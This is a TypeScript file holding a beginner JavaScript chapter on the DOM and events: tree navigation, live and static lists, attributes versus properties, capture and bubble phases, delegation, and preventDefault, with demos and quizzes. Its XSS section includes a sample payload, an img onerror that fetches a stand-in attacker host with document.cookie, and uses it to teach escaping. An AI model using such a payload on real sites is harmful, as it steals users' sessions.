import type { Chapter } from "../types";

export const domEvents: Chapter = {
  id: "dom-events",
  num: "B14",
  title: "DOM & events",
  short: "DOM & events",
  levels: ["beginner"],
  prerequisites: ["in-the-browser", "functions-basics", "objects-arrays-basics", "this-keyword", "closures"],
  practice: ["ex-event-path", "ex-find-closest", "ex-mini-emitter", "ex-dataset-key"],
  ready: true,
  subtitle: "The page is a tree of live objects, and events are messages that travel along it.",
  body: `<h3>The DOM is a tree of objects you hold on to</h3>
<p>
  <a href="/notes/in-the-browser">Inside the browser</a> showed how the
  parser turns HTML into the DOM while the bytes arrive. This chapter
  starts where that one stops: the tree exists, and your code wants to
  find things in it, change them, and react to the user.
</p>
<p>
  The DOM is not text. It is a set of JavaScript objects that point at
  each other: each has a <code>parentNode</code> pointing up and a
  <code>childNodes</code> list pointing down. After
  <code>const btn = document.querySelector("button")</code>,
  <code>btn</code> holds a reference to one of those objects, like any
  object reference from
  <a href="/notes/objects-arrays-basics">Objects and arrays</a>. Change a
  property on it and the page changes, because the browser renders from
  the same objects.
</p>
<p>
  Not every node is an element. The tree holds <b>element</b> nodes (one
  per tag), <b>text</b> nodes (the characters between tags), comment
  nodes, and the <code>document</code> node at the root. The detail that
  surprises people is that the whitespace between tags is text too:
</p>
<pre><code>&lt;ul id="todo"&gt;
  &lt;li&gt;Milk&lt;/li&gt;
  &lt;li&gt;Eggs&lt;/li&gt;
&lt;/ul&gt;

todo.childNodes.length;   <span class="c">// 5: text "\\n  ", li, text "\\n  ", li, text "\\n"</span>
todo.children.length;     <span class="c">// 2: elements only</span></code></pre>
<p>
  So navigation properties come in two flavours, one that counts all
  nodes and one with <code>Element</code> in its name that skips text.
  You nearly always want the element version. The playground below runs
  real DOM calls and logs each one.
</p>

<div class="demo">
  <div class="demo__bar">Live DOM playground</div>
  <div class="demo__body">
    <div class="dom-sandbox" id="de-sandbox">
      <h4>Sandbox page</h4>
      <p id="de-text">Click a button below to change me.</p>
      <ul id="de-list">
        <li>Item 1</li>
        <li>Item 2</li>
      </ul>
      <form id="de-form">
        <input id="de-input" type="text" placeholder="type something, then press Enter" />
        <button class="btn" type="submit">Submit</button>
      </form>
    </div>
    <div class="demo__ctl">
      <button class="btn" id="de-text-btn" type="button">Change text</button>
      <button class="btn" id="de-class-btn" type="button">Toggle highlight</button>
      <button class="btn" id="de-add-btn" type="button">Add list item</button>
      <button class="btn" id="de-remove-btn" type="button">Remove last item</button>
      <button class="btn btn--ghost" id="de-reset-btn" type="button">Reset</button>
    </div>
    <p class="demo__note">Every click is logged with the DOM call that ran. Press Enter in the text box: the form's submit listener runs, exactly as when you press Submit.</p>
    <div class="demo__term" id="de-log"></div>
  </div>
</div>

<script>
(function () {
  var sandbox = document.getElementById("de-sandbox");
  if (!sandbox) return;
  if (sandbox.dataset.demoInit) return;
  sandbox.dataset.demoInit = "1";

  var textEl = document.getElementById("de-text");
  var listEl = document.getElementById("de-list");
  var formEl = document.getElementById("de-form");
  var inputEl = document.getElementById("de-input");
  var logEl = document.getElementById("de-log");

  var TEXTS = [
    "Click a button below to change me.",
    "This sentence was set with textContent: a real DOM write."
  ];
  var textIndex = 0;
  var itemCount = 2;

  function items() {
    var n = listEl.children.length;
    return n + (n === 1 ? " item" : " items") + " now";
  }

  function log(msg) {
    var line = document.createElement("div");
    line.className = "ok";
    line.textContent = msg;
    logEl.appendChild(line);
    logEl.scrollTop = logEl.scrollHeight;
  }

  document.getElementById("de-text-btn").addEventListener("click", function () {
    textIndex = (textIndex + 1) % TEXTS.length;
    textEl.textContent = TEXTS[textIndex];
    log("textEl.textContent = '" + TEXTS[textIndex] + "'");
  });

  document.getElementById("de-class-btn").addEventListener("click", function () {
    var on = textEl.classList.toggle("de-highlight");
    log("textEl.classList.toggle('de-highlight') returned " + on);
  });

  document.getElementById("de-add-btn").addEventListener("click", function () {
    itemCount++;
    var li = document.createElement("li");
    li.textContent = "Item " + itemCount;
    listEl.append(li);
    log("createElement('li'), then listEl.append(li): " + items());
  });

  document.getElementById("de-remove-btn").addEventListener("click", function () {
    var last = listEl.lastElementChild;
    if (!last) { log("lastElementChild is null: nothing left to remove"); return; }
    last.remove();
    log("listEl.lastElementChild.remove(): " + items());
  });

  formEl.addEventListener("submit", function (e) {
    e.preventDefault();
    log("submit listener: e.preventDefault() stopped the page load; value is '" + inputEl.value + "'");
    inputEl.value = "";
  });

  document.getElementById("de-reset-btn").addEventListener("click", function () {
    textIndex = 0;
    textEl.textContent = TEXTS[0];
    textEl.classList.remove("de-highlight");
    var first = document.createElement("li");
    first.textContent = "Item 1";
    var second = document.createElement("li");
    second.textContent = "Item 2";
    listEl.replaceChildren(first, second);
    itemCount = 2;
    inputEl.value = "";
    logEl.replaceChildren();
    log("reset to the starting state");
  });
})();
</script>

<h3>Finding elements</h3>
<table>
  <tr><th>Call</th><th>Returns</th><th>When nothing matches</th></tr>
  <tr><td><code>document.getElementById("todo")</code></td><td>the element with that id (no <code>#</code>)</td><td><code>null</code></td></tr>
  <tr><td><code>el.querySelector(css)</code></td><td>the first match in document order</td><td><code>null</code></td></tr>
  <tr><td><code>el.querySelectorAll(css)</code></td><td>a static <code>NodeList</code> of every match</td><td>an empty <code>NodeList</code></td></tr>
  <tr><td><code>el.getElementsByClassName(name)</code></td><td>a live <code>HTMLCollection</code></td><td>an empty collection</td></tr>
</table>
<p>
  <code>querySelector</code> and <code>querySelectorAll</code> take any
  CSS selector, so <code>"ul li:last-child"</code>,
  <code>"[data-state=open]"</code> and <code>"input[type=email]"</code>
  all work, so reach for them by default. Plan for <code>null</code>: a
  script that runs before the parser reaches the element finds nothing,
  a loading-order problem covered under <code>defer</code> in
  <a href="/notes/in-the-browser">Inside the browser</a>.
</p>

<h4>Static and live lists</h4>
<p>
  <code>querySelectorAll</code> takes a snapshot. The list it returns
  never changes, even if matching elements are added or removed later.
  <code>getElementsByClassName</code>, <code>getElementsByTagName</code>,
  <code>el.children</code> and <code>el.childNodes</code> are
  <b>live</b>: they re-check the tree each time you read them.
</p>
<pre><code><span class="c">// two &lt;li class="item"&gt; in the list to start with</span>
const live = list.getElementsByClassName("item");
const snap = list.querySelectorAll(".item");

const li = document.createElement("li");
li.className = "item";
list.append(li);

live.length;   <span class="c">// 3: it looked again</span>
snap.length;   <span class="c">// 2: the snapshot from before the append</span></code></pre>
<p>
  A live list bites when you change the tree while looping over it.
  Removing <code>live[0]</code> shifts every later element down one
  index, so a <code>for</code> loop that counts up skips every second
  element. Copy it first with <code>Array.from(live)</code>, or use
  <code>querySelectorAll</code>, whose snapshot cannot shift.
</p>

<h4>A scoped query still matches against the whole document</h4>
<p>
  <code>el.querySelector("div span")</code> looks like "a span inside a
  div inside <code>el</code>". It is not. The browser matches the whole
  selector against the whole document, then keeps the results that sit
  inside <code>el</code>. If <code>el</code> is itself a
  <code>div</code>, or sits inside one, the <code>div</code> part is
  already satisfied from outside:
</p>
<pre><code>&lt;div id="card"&gt;&lt;span&gt;hi&lt;/span&gt;&lt;/div&gt;

card.querySelector("div span");          <span class="c">// the span: "div" matched card itself</span>
card.querySelector(":scope div span");   <span class="c">// null: :scope pins the selector to card</span></code></pre>

<h3>Walking the tree</h3>
<p>
  From one element you can reach its relatives without a new search;
  each property is a cheap pointer read.
</p>
<table>
  <tr><th>Property or method</th><th>Gives you</th></tr>
  <tr><td><code>el.parentElement</code></td><td>the parent element, or <code>null</code> at the top</td></tr>
  <tr><td><code>el.children</code>, <code>firstElementChild</code>, <code>lastElementChild</code></td><td>element children only, skipping text</td></tr>
  <tr><td><code>el.nextElementSibling</code>, <code>previousElementSibling</code></td><td>the neighbouring element at the same level</td></tr>
  <tr><td><code>el.closest(css)</code></td><td>the nearest element, starting with <code>el</code> itself and walking up, that matches; or <code>null</code></td></tr>
  <tr><td><code>el.matches(css)</code></td><td><code>true</code> if <code>el</code> itself matches</td></tr>
  <tr><td><code>a.contains(b)</code></td><td><code>true</code> if <code>b</code> is <code>a</code> or anywhere inside it</td></tr>
</table>
<p>
  <code>closest</code> matters most, because delegation is built on it.
  It is a short loop: test the element; if it fails, move to the parent
  and test again, until a match or the top of the tree. It includes the
  starting element, and it climbs all the way to
  <code>&lt;html&gt;</code>: it does not know where your component ends,
  which matters later.
</p>

<h3>Creating, moving and removing nodes</h3>
<pre><code>const li = document.createElement("li");   <span class="c">// exists, but is not in the page yet</span>
li.textContent = "Bread";
li.dataset.id = "41";

list.append(li);               <span class="c">// last child; append also accepts strings and several nodes</span>
list.prepend(li);              <span class="c">// MOVES li to the front: a node lives in one place</span>
li.before(other);              <span class="c">// insert other just before li, as a sibling</span>
li.replaceWith(newer);         <span class="c">// swap li out</span>
li.remove();                   <span class="c">// detach; li still exists while you hold a reference</span>

list.replaceChildren();        <span class="c">// remove every child in one call</span>
list.replaceChildren(a, b);    <span class="c">// or replace them all with these</span></code></pre>
<p>
  The older names, <code>appendChild</code>, <code>insertBefore</code>
  and <code>removeChild</code>, still work and appear in a lot of code.
  The newer ones are shorter and take several nodes or strings at once,
  and <code>before</code>, <code>replaceWith</code> and
  <code>remove</code> work from the node itself, with no reference to
  its parent.
</p>
<p>
  Inserting a node that is already in the tree <b>moves</b> it. Since a
  node has exactly one <code>parentNode</code> pointer, it cannot sit in
  two places. To get a copy, call <code>el.cloneNode(true)</code>
  (<code>true</code> means "children too"). A clone copies attributes,
  including <code>id</code>, so change the id before inserting it, and
  it does not copy listeners added with <code>addEventListener</code>.
</p>

<h3>textContent, innerHTML and XSS</h3>
<p>
  There are two ways to put words into an element, and they differ in
  one decisive way: whether the string is parsed as HTML.
</p>
<pre><code>el.textContent = "&lt;b&gt;hi&lt;/b&gt;";   <span class="c">// shows the characters &lt;b&gt;hi&lt;/b&gt;: one text node</span>
el.innerHTML   = "&lt;b&gt;hi&lt;/b&gt;";   <span class="c">// shows a bold hi: the string ran through the HTML parser</span></code></pre>
<p>
  Parsing is the risk. Imagine a comment box that shows each user's
  name with <code>innerHTML</code>, and someone registers with this
  name:
</p>
<pre><code>const name = '&lt;img src=x onerror="fetch(\\'https://evil.example/?c=\\' + document.cookie)"&gt;';
item.innerHTML = "Posted by " + name;</code></pre>
<p>
  The parser sees a real <code>&lt;img&gt;</code> tag. The image fails to
  load, its <code>onerror</code> attribute runs as JavaScript, and that
  JavaScript runs <em>as your page</em>, with your origin and your
  logged-in user's session. This is
  <b>cross-site scripting (XSS)</b>: an attacker's text is promoted to
  code because your code put it somewhere that parses code. A
  <code>&lt;script&gt;</code> tag inserted with <code>innerHTML</code>
  does not run, which gives a false sense of safety; event-handler
  attributes like <code>onerror</code> do. <code>outerHTML</code>,
  <code>insertAdjacentHTML</code> and <code>document.write</code> parse
  their input too and carry the same risk.
</p>
<p>
  The fix is to keep data as data:
</p>
<ul>
  <li><b>Text</b>: <code>textContent</code>, or <code>append("some string")</code>, which inserts a text node. Neither ever parses.</li>
  <li><b>Structure plus text</b>: build elements with <code>createElement</code>, then set each piece of user text with <code>textContent</code>. The structure comes from your code; only the words come from the user.</li>
  <li><b>A string of HTML you must build</b>: escape every user value first, as below.</li>
  <li><b>HTML written by users</b> (a rich-text comment): run it through a maintained sanitiser such as DOMPurify. A built-in <code>setHTML()</code> method that sanitises as it inserts is arriving in browsers; check support before relying on it.</li>
</ul>
<p>
  Escaping replaces the five characters that HTML treats as syntax with
  entity names, so the parser reads them as plain characters. Run it
  and look at the output:
</p>
<div class="try">
  <pre><code>function escapeHtml(text) {
  return String(text)
    .replaceAll("&amp;", "&amp;amp;")     <span class="c">// first, or it would re-escape the others</span>
    .replaceAll("&lt;", "&amp;lt;")
    .replaceAll("&gt;", "&amp;gt;")
    .replaceAll('"', "&amp;quot;")
    .replaceAll("'", "&amp;#39;");
}

const name = '&lt;img src=x onerror="alert(1)"&gt;';
console.log("&lt;li&gt;" + escapeHtml(name) + "&lt;/li&gt;");
console.log(escapeHtml("Tom &amp; Jerry"));</code></pre>
</div>
<p class="sub">
  The <code>&amp;</code> line must run first: if it ran last, it would
  turn the <code>&amp;lt;</code> you just produced into
  <code>&amp;amp;lt;</code>, and the page would show the entity name
  instead of a <code>&lt;</code>. Escaping makes a value safe between
  tags and inside a quoted attribute. It does not make a value safe
  inside a <code>&lt;script&gt;</code>, a <code>style</code>, or an
  <code>href</code> that could be <code>javascript:...</code>; those
  need their own rules, covered in the
  <a href="/notes/security">Security</a> chapter.
</p>
<p>
  <code>innerText</code> returns only the rendered text, so reading it
  can force layout (see <a href="/notes/in-the-browser">Inside the browser</a>);
  <code>textContent</code> just joins the text nodes and is the default.
</p>

<h3>Attributes and properties are two different things</h3>
<p>
  HTML attributes are the strings written in the markup. DOM properties
  are fields on the element object. For many of them the browser links
  the two (the spec word is "reflects"), so setting
  <code>el.id</code> changes the <code>id</code> attribute and the
  other way round. That makes them look like one thing until the cases
  where they differ:
</p>
<table>
  <tr><th>Markup, then what happens</th><th><code>getAttribute(...)</code></th><th>Property</th></tr>
  <tr><td><code>&lt;input value="ana"&gt;</code>, user types "bob"</td><td><code>"ana"</code>: the starting value</td><td><code>input.value</code> is <code>"bob"</code>: the current value</td></tr>
  <tr><td><code>&lt;input type="checkbox" checked&gt;</code>, user unticks it</td><td><code>""</code>: still present</td><td><code>checked</code> is <code>false</code></td></tr>
  <tr><td><code>&lt;a href="/docs"&gt;</code></td><td><code>"/docs"</code>, as written</td><td><code>a.href</code> is the full URL, <code>"https://site.example/docs"</code></td></tr>
  <tr><td><code>&lt;button disabled="false"&gt;</code></td><td><code>"false"</code></td><td><code>disabled</code> is <code>true</code>: presence is what counts</td></tr>
  <tr><td><code>&lt;div class="card open"&gt;</code></td><td><code>"card open"</code></td><td><code>className</code> is the same string; <code>classList</code> is a set-like view</td></tr>
  <tr><td><code>&lt;label for="email"&gt;</code></td><td><code>"email"</code></td><td><code>htmlFor</code>, because <code>for</code> was a reserved word</td></tr>
  <tr><td><code>&lt;li data-user-id="42"&gt;</code></td><td><code>"42"</code></td><td><code>dataset.userId</code> is <code>"42"</code>, a string</td></tr>
</table>
<p>
  The first two rows cause the bugs. For form fields the attribute is
  the <em>default</em> (also <code>defaultValue</code>,
  <code>defaultChecked</code>, what a reset goes back to) and the
  property is the <em>state</em>. Read the property for what the user
  sees.
</p>
<p>
  Boolean attributes such as <code>disabled</code>,
  <code>hidden</code> and <code>checked</code> are on when present,
  whatever their value. To turn one off, remove it:
  <code>removeAttribute("disabled")</code>, set the property to
  <code>false</code>, or use <code>toggleAttribute("disabled", on)</code>.
</p>
<p>
  For classes, use <code>classList</code>: <code>add</code>,
  <code>remove</code>, <code>contains</code>, and
  <code>toggle(name, force)</code>, which returns whether the class is
  now present; with <code>force</code> it means "add if true, remove if
  false". For your own data on an
  element, use <code>data-*</code> attributes and read them through
  <code>dataset</code>. The name conversion is mechanical: drop
  <code>data-</code>, then every <code>-</code> followed by a lowercase
  letter is removed and the letter is upper-cased, so
  <code>data-user-id</code> becomes <code>userId</code>. The
  "dataset keys" exercise has you write that rule, edge cases included.
  Every value comes back as a string, so with
  <code>data-count="41"</code>, <code>dataset.count + 1</code> is
  <code>"411"</code>; convert with <code>Number(...)</code> first.
</p>

<h3>Listening: addEventListener and the event object</h3>
<p>
  An event is an object the browser creates when something happens (a
  click, a key, a submit, an image loading) and hands to every listener
  registered for that type on the elements involved.
</p>
<pre><code>button.addEventListener("click", function onSave(event) {
  event.type;            <span class="c">// "click"</span>
  event.target;          <span class="c">// the element the event happened on: maybe the icon inside the button</span>
  event.currentTarget;   <span class="c">// the element this listener is attached to: the button</span>
  event.eventPhase;      <span class="c">// 1 capturing, 2 at target, 3 bubbling</span>
  event.isTrusted;       <span class="c">// true when the user caused it, false for dispatchEvent</span>
});</code></pre>
<p>
  Within one phase, listeners on one element run in the order they were
  added, one after another on the <a href="/notes/single-thread">one thread</a>,
  so a slow listener delays everything after it, including the next frame.
</p>
<p>
  You may also see <code>button.onclick = fn</code>. That is a plain
  property holding one function, so a second assignment replaces the
  first; <code>addEventListener</code> listeners stack. For
  <code>this</code> inside a listener, and why
  <code>event.currentTarget</code> is the clearer choice, see
  <a href="/notes/this-keyword">The this keyword</a>.
</p>

<h3>One click, three phases</h3>
<p>
  Click a <code>&lt;span&gt;</code> inside a <code>&lt;button&gt;</code>
  inside an <code>&lt;li&gt;</code>. In a sense all three were clicked,
  so the browser needs a rule for which listeners hear it, in what
  order. Early browsers disagreed (Netscape ran outer elements first,
  Internet Explorer the innermost), and the standard kept both, one
  after the other. Before running any listener, the
  browser computes the <b>propagation path</b>: the target, its parent,
  its parent's parent, up to <code>document</code> and
  <code>window</code>. Then it walks that path twice.
</p>
<ol>
  <li><b>Capture phase</b>, top down: <code>window</code> to the target's parent. Only listeners registered with <code>capture: true</code> run. <code>eventPhase</code> is 1.</li>
  <li><b>Target phase</b>, at the target itself. Its capture listeners run, then its ordinary ones. <code>eventPhase</code> is 2.</li>
  <li><b>Bubble phase</b>, bottom up: the target's parent back to <code>window</code>. Only ordinary listeners run. <code>eventPhase</code> is 3.</li>
</ol>

<figure>
  <svg viewBox="0 0 680 430" class="dg" role="img" aria-label="An event's path: capture runs down from window to the target, the target phase runs capture then bubble listeners on the target, and bubbling runs back up to window">
    <g class="rough">
      <rect class="box" x="250" y="20" width="180" height="44" rx="8" />
      <rect class="box" x="250" y="96" width="180" height="44" rx="8" />
      <rect class="box" x="250" y="172" width="180" height="44" rx="8" />
      <rect class="box" x="250" y="248" width="180" height="44" rx="8" />
      <rect class="boxy" x="250" y="324" width="180" height="56" rx="8" />
    </g>
    <text class="lbl" x="340" y="47" text-anchor="middle">window, document</text>
    <text class="lbl" x="340" y="123" text-anchor="middle">ul#todo</text>
    <text class="lbl" x="340" y="199" text-anchor="middle">li data-id="7"</text>
    <text class="lbl" x="340" y="275" text-anchor="middle">button.del</text>
    <text class="lbl" x="340" y="350" text-anchor="middle">span (target)</text>
    <text class="sm" x="340" y="370" text-anchor="middle">capture listeners, then the rest</text>
    <line class="lng" x1="210" y1="44" x2="210" y2="340" marker-end="url(#arrow)" />
    <line class="lnr" x1="470" y1="350" x2="470" y2="48" marker-end="url(#arrow)" />
    <text class="lbl gr" x="190" y="170" text-anchor="end">1 capture</text>
    <text class="sm" x="190" y="192" text-anchor="end">capture: true</text>
    <text class="sm" x="190" y="210" text-anchor="end">listeners, top down</text>
    <text class="lbl rd" x="490" y="170">3 bubble</text>
    <text class="sm" x="490" y="192">ordinary listeners,</text>
    <text class="sm" x="490" y="210">bottom up</text>
    <text class="lbl" x="340" y="412" text-anchor="middle">2 target phase</text>
  </svg>
  <figcaption>The path is fixed before any listener runs. Capture listeners hear the event on the way down, the target hears it in the middle, and ordinary listeners hear it on the way back up. A click on the span reaches the list's listeners even though nobody clicked the list as such.</figcaption>
</figure>

<p>
  Because the path is computed first, a listener that removes the
  target from the page does not stop the ancestors hearing the event.
  And a listener added to the element whose listeners are running right
  now waits for the next event, because that element's list was copied
  before its listeners started.
</p>
<p>
  Most code uses only the bubble phase, the default. Capture is for an
  ancestor that must see an event before any child can react, such as
  a click logger or a "click outside to close" overlay. In the demo
  below each box has a capture listener and an ordinary one.
</p>

<div class="demo">
  <div class="demo__bar">Three phases, live</div>
  <div class="demo__body">
    <div class="dom-sandbox" id="dph-sandbox">
      <div class="ev-box ev-box--outer" id="dph-outer">
        outer
        <div class="ev-box ev-box--middle" id="dph-middle">
          middle
          <div class="ev-box ev-box--inner" id="dph-inner">inner: click me</div>
        </div>
      </div>
    </div>
    <div class="demo__ctl">
      <label class="ev-check"><input type="checkbox" id="dph-stop" /> middle's capture listener calls stopPropagation()</label>
      <button class="btn" id="dph-ping" type="button">Dispatch a non-bubbling event at inner</button>
      <button class="btn btn--ghost" id="dph-clear" type="button">Clear log</button>
    </div>
    <p class="demo__note">Click inner, then the middle box's own text: the path gets shorter, and currentTarget names the box whose listener runs. Then tick the box and click middle again: even middle's own ordinary listener is skipped.</p>
    <div class="demo__term" id="dph-log"></div>
  </div>
</div>
<script>
(function () {
  var box = document.getElementById("dph-sandbox");
  if (!box) return;
  if (box.dataset.demoInit) return;
  box.dataset.demoInit = "1";

  var logEl = document.getElementById("dph-log");
  var stopBox = document.getElementById("dph-stop");
  var PHASE = ["0 none", "1 capturing", "2 at target", "3 bubbling"];
  var count = 0;

  function log(msg, cls) {
    var line = document.createElement("div");
    line.className = cls || "ok";
    line.textContent = msg;
    logEl.appendChild(line);
    logEl.scrollTop = logEl.scrollHeight;
  }

  function short(el) { return el.id.slice(4); }

  function listener(name, capture) {
    return function (e) {
      count++;
      log(count + ". " + name + " " + (capture ? "capture" : "ordinary") + " listener | eventPhase " +
        PHASE[e.eventPhase] + " | target " + short(e.target) + " | currentTarget " + short(e.currentTarget));
      if (capture && name === "middle" && stopBox.checked) {
        e.stopPropagation();
        log("   stopPropagation() in middle's capture listener: no listener after this one runs", "dim");
      }
    };
  }

  ["outer", "middle", "inner"].forEach(function (name) {
    var el = document.getElementById("dph-" + name);
    ["click", "ping"].forEach(function (type) {
      el.addEventListener(type, listener(name, true), { capture: true });
      el.addEventListener(type, listener(name, false));
    });
  });

  box.addEventListener("click", function () {
    count = 0;
    log("--- click", "dim");
  }, { capture: true });

  document.getElementById("dph-ping").addEventListener("click", function () {
    count = 0;
    log("--- dispatchEvent(new Event('ping', { bubbles: false })) at inner", "dim");
    document.getElementById("dph-inner").dispatchEvent(new Event("ping", { bubbles: false }));
  });

  document.getElementById("dph-clear").addEventListener("click", function () {
    logEl.replaceChildren();
  });
})();
</script>
<p class="sub">
  A click on inner runs six listeners: three capture ones top down,
  inner's ordinary one, then middle and outer going up. The
  non-bubbling event runs four: <code>bubbles: false</code> removes only
  the bubble phase.
</p>

<h4>Dry run: a click on the icon inside a delete button</h4>
<p>
  The markup is <code>ul#todo &gt; li[data-id="7"] &gt; button.del &gt; span</code>,
  and the click lands on the <code>span</code>, which has no listeners.
  Five are registered, in this order: the list's ordinary (delegation)
  listener, the list's capture listener, the item's ordinary listener,
  and the button's ordinary and capture listeners.
</p>
<table>
  <tr><th>Step</th><th>Listener that runs</th><th><code>eventPhase</code></th><th><code>target</code></th><th><code>currentTarget</code></th><th>Why now</th></tr>
  <tr><td>1</td><td>list, capture</td><td>1</td><td>span</td><td>ul</td><td>capture walks down, and ul is the first element on the path with a capture listener</td></tr>
  <tr><td>2</td><td>button, capture</td><td>1</td><td>span</td><td>button</td><td>still on the way down; the li has no capture listener</td></tr>
  <tr><td>3</td><td>none</td><td>2</td><td>span</td><td>span</td><td>the target phase runs, but the span has no listeners</td></tr>
  <tr><td>4</td><td>button, ordinary</td><td>3</td><td>span</td><td>button</td><td>bubbling starts at the target's parent</td></tr>
  <tr><td>5</td><td>item, ordinary</td><td>3</td><td>span</td><td>li</td><td>one level up</td></tr>
  <tr><td>6</td><td>list, ordinary</td><td>3</td><td>span</td><td>ul</td><td>delegation: <code>target.closest(".del")</code> finds the button, and its <code>closest("li").dataset.id</code> is <code>"7"</code></td></tr>
</table>
<p class="sub">
  The event object, the target and the path stay fixed; only
  <code>currentTarget</code> and <code>eventPhase</code> move.
  Registration order mattered nowhere: the path decides, and
  registration order only breaks ties on one element in one phase.
</p>

<p>
  Dispatch can be modelled with plain objects. The "Event path"
  exercise extends this simulator with <code>stopPropagation</code>.
</p>
<div class="predict" data-answer="a">
  <p class="predict__ask">Predict the output</p>
  <pre><code>function dispatch(path, listeners) {     <span class="c">// path: root first, target last</span>
  const log = [];
  for (const node of path)                  <span class="c">// capture: down to and including the target</span>
    for (const l of listeners)
      if (l.node === node &amp;&amp; l.capture) log.push(l.name);
  for (const node of [...path].reverse())   <span class="c">// bubble: the target, then back up</span>
    for (const l of listeners)
      if (l.node === node &amp;&amp; !l.capture) log.push(l.name);
  return log;
}

const listeners = [
  { node: "button", capture: false, name: "button ordinary" },
  { node: "ul",     capture: false, name: "ul ordinary" },
  { node: "button", capture: true,  name: "button capture" },
  { node: "li",     capture: true,  name: "li capture" },
  { node: "ul",     capture: true,  name: "ul capture" },
];
console.log(dispatch(["ul", "li", "button"], listeners).join(", "));</code></pre>
  <ul class="predict__choices">
    <li data-choice="a"><code>ul capture, li capture, button capture, button ordinary, ul ordinary</code></li>
    <li data-choice="b"><code>ul capture, li capture, button ordinary, button capture, ul ordinary</code></li>
    <li data-choice="c"><code>button ordinary, ul ordinary, button capture, li capture, ul capture</code></li>
    <li data-choice="d"><code>button capture, li capture, ul capture, button ordinary, ul ordinary</code></li>
  </ul>
  <div class="predict__why">
    <p>
      The path decides, not the array order. Capture listeners run top
      down, and the button is the target, so its capture listener runs
      at the end of that walk. Then ordinary listeners run from the
      target upward. Choice b is what older browser versions did: they
      ran the target's listeners in registration order whatever their
      capture flag. The DOM standard, and current browsers, run the
      target's capture listeners first.
    </p>
  </div>
</div>

<h4>Events that do not bubble</h4>
<p>
  <code>focus</code> and <code>blur</code> do not bubble; their
  bubbling twins are <code>focusin</code> and <code>focusout</code>.
  <code>mouseenter</code> and <code>mouseleave</code> do not either,
  unlike <code>mouseover</code> and <code>mouseout</code>. Nor do
  <code>load</code> and <code>error</code> on an image. The capture
  phase runs whether or not an event bubbles, so a capture listener on
  an ancestor still hears them; that is the escape hatch.
</p>

<h3>target versus currentTarget</h3>
<p>
  <code>target</code> is where the event happened, fixed for the whole
  trip; <code>currentTarget</code> is the element whose listener is
  running. The common bug is reading <code>target</code> when you meant
  the element you attached to: click the icon inside a button and
  <code>target.dataset.id</code> is <code>undefined</code>. Use
  <code>currentTarget</code> for "my element", and <code>target</code>
  only to ask "where inside me?", which is delegation.
  <code>currentTarget</code> is also only set during dispatch; after an
  <code>await</code> it is <code>null</code>, so copy it first.
</p>
<pre><code>row.addEventListener("click", async (event) =&gt; {
  const el = event.currentTarget;   <span class="c">// the row: copy it while it is set</span>
  await save();
  event.currentTarget;              <span class="c">// null: dispatch finished long ago</span>
  el.classList.add("saved");        <span class="c">// fine</span>
});</code></pre>

<h3>Delegation: one listener for many children</h3>
<p>
  A list of 500 rows, each with a delete button, could have 500
  listeners. Bubbling offers a better design: one listener on the list,
  which every click inside it reaches, and a question inside the
  listener about where the click came from.
</p>
<pre><code>list.addEventListener("click", (event) =&gt; {
  const btn = event.target.closest("button.del");
  if (!btn || !list.contains(btn)) return;   <span class="c">// not a delete click, or not in this list</span>
  const row = btn.closest("li");
  removeTodo(row.dataset.id);
});</code></pre>
<p>
  One listener replaces hundreds, rows added later just work, and
  replaced rows leave no listeners to clean up.
  <code>closest</code> climbs from an inner span to the button, and
  returns <code>null</code> for a click on the list's padding. The
  <code>contains</code> check is the line people leave out:
  <code>closest</code> climbs past the list to the whole document, so in
  nested markup it can find a match that is <em>outside</em> the
  element you delegated from.
</p>
<div class="predict" data-answer="b">
  <p class="predict__ask">Predict the output</p>
  <pre><code>function closest(node, tag) {
  for (let n = node; n; n = n.parent) if (n.tag === tag) return n;
  return null;
}
function contains(box, node) {
  for (let n = node; n; n = n.parent) if (n === box) return true;
  return false;
}

<span class="c">// a dropdown menu that sits inside a navigation list item</span>
const navItem = { tag: "li",   name: "nav item", parent: null };
const menu    = { tag: "ul",   name: "menu",     parent: navItem };
const option  = { tag: "li",   name: "option",   parent: menu };
const label   = { tag: "span", name: "label",    parent: option };

function onMenuClick(target) {   <span class="c">// the listener delegated on menu</span>
  const li = closest(target, "li");
  if (!li) return "nothing";
  return contains(menu, li) ? li.name : "outside: " + li.name;
}
console.log(onMenuClick(label));
console.log(onMenuClick(menu));
console.log(onMenuClick(option));</code></pre>
  <ul class="predict__choices">
    <li data-choice="a"><code>option, nothing, option</code></li>
    <li data-choice="b"><code>option, outside: nav item, option</code></li>
    <li data-choice="c"><code>label, menu, option</code></li>
    <li data-choice="d"><code>option, option, option</code></li>
  </ul>
  <div class="predict__why">
    <p>
      A click on the label climbs one level to the option. A click on
      the menu's own padding has the menu as its target; the menu is not
      an <code>li</code>, so <code>closest</code> keeps climbing and
      finds the navigation item, which is outside the menu. Without the
      <code>contains</code> check the listener would act on the wrong
      element. The real <code>closest</code> behaves the same way.
    </p>
  </div>
</div>
<p>
  Delegation needs an event that bubbles (<code>focusin</code>, not
  <code>focus</code>) and breaks if a child calls
  <code>stopPropagation</code>. For events that fire dozens of times a
  second, such as <code>pointermove</code>, the <code>closest</code>
  walk runs on every one; it is usually cheap, but measure before
  delegating them over a large, deep area.
</p>

<h3>preventDefault versus stopPropagation</h3>
<p>
  Many events have a built-in reaction, the <b>default action</b>: a
  submit loads a page, a link navigates, a wheel scrolls. Separately,
  the event travels its path. Two methods control these two things, each
  only its own.
</p>
<table>
  <tr><th>Call</th><th>Other listeners on the path</th><th>Browser's default action</th></tr>
  <tr><td><code>preventDefault()</code></td><td>still run</td><td>cancelled, if the event is cancelable</td></tr>
  <tr><td><code>stopPropagation()</code></td><td>the rest of this element's listeners for this phase run; nothing further along the path does</td><td>still happens</td></tr>
  <tr><td><code>stopImmediatePropagation()</code></td><td>nothing else runs, not even the next listener on this element</td><td>still happens</td></tr>
</table>
<p>
  <code>preventDefault()</code> does nothing on an event that is not
  cancelable, <code>event.defaultPrevented</code> tells later listeners
  someone cancelled it, and <code>dispatchEvent</code> then returns
  <code>false</code>, so code firing its own events can ask "did anyone
  veto this?". A standalone <code>EventTarget</code>, which also exists
  in workers and Node, shows it all:
</p>
<div class="try">
  <pre><code>const doc = new EventTarget();

doc.addEventListener("save", (e) =&gt; {
  console.log("first listener, phase " + e.eventPhase);
  e.preventDefault();             <span class="c">// veto the save</span>
  e.stopImmediatePropagation();   <span class="c">// and stop the second listener</span>
});
doc.addEventListener("save", () =&gt; console.log("second listener"));

const cancelable = new Event("save", { cancelable: true });
console.log("returned " + doc.dispatchEvent(cancelable) + ", defaultPrevented " + cancelable.defaultPrevented);

